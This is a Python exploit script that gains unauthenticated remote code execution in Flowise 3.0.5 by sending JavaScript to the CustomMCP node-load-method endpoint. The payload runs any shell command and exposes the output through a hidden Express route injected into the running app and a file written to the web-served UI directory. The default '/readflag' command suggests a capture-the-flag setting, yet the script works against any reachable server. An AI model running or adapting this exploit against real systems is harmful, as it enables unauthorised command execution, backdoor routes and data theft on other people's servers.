#!/usr/bin/env python3
"""flowise-old: unauthenticated RCE in Flowise 3.0.5 via the CustomMCP node-load-method sink.

POST /api/v1/node-load-method/customMCP -> CustomMCP.loadMethods.listActions -> getTools
  -> convertToValidJSONString(inputs.mcpServerConfig) -> Function('return ' + s)()
Main-realm eval, no sandbox (CVE-2025-59528 class).

Two independent exfil channels, so the exploit does not depend on the server running as root:
  1. register an Express GET route on the live app (in-memory, works for any uid)
  2. write the output into the statically served flowise-ui build dir (needs write access)

usage: flowise-old-rce2.py http://host:port [--cmd CMD]
"""
import json
import sys
import uuid
import urllib.request

SINK = "/api/v1/node-load-method/customMCP"
FLOWISE = "/usr/local/lib/node_modules/flowise"
UI = FLOWISE + "/node_modules/flowise-ui/build"


def post(url, body, timeout=90):
    req = urllib.request.Request(url, data=json.dumps(body).encode(),
                                 headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def get(url, timeout=30):
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def build_expr(cmd, name):
    route = "/" + name
    return (
        "(function(){"
        "var m=process.mainModule;"
        "var p=m.require('child_process');"
        "var f=m.require('fs');"
        "var o='';"
        "try{o=p.execSync(%s).toString()}catch(e){o='ERR:'+e.message}"
        "try{f.writeFileSync(%s,o)}catch(e){}"
        "try{var g=m.require(%s);var a=g.getRunningExpressApp().app;"
        "var st=a._router.stack;var n=st.length;"
        "a.get(%s,function(q,r){r.type('text/plain').send(o)});"
        "if(st.length>n){st.unshift(st.pop())}"  # insert ahead of the SPA catch-all
        "}catch(e){}"
        "return {}"
        "})()" % (json.dumps(cmd), json.dumps(UI + "/" + name + ".txt"),
                  json.dumps(FLOWISE + "/dist/utils/getRunningExpressApp.js"), json.dumps(route))
    )


def main():
    base = sys.argv[1].rstrip("/")
    cmd = "/readflag"
    if "--cmd" in sys.argv:
        cmd = sys.argv[sys.argv.index("--cmd") + 1]
    name = "zz_%s" % uuid.uuid4().hex[:8]

    code, body = post(base + SINK, {"loadMethod": "listActions", "inputs": {"mcpServerConfig": build_expr(cmd, name)}})
    print("[*] POST %s -> %s %s" % (SINK, code, body[:160].replace("\n", " ")))

    ok = False
    for path in ("/" + name, "/" + name + ".txt"):
        code, out = get(base + path)
        if "<!DOCTYPE html>" in out or not out.strip():
            print("[!] GET %s -> %s (no data)" % (path, code))
            continue
        print("[*] GET %s -> %s" % (path, code))
        print("[*] output:")
        print(out.strip())
        ok = True
        break
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
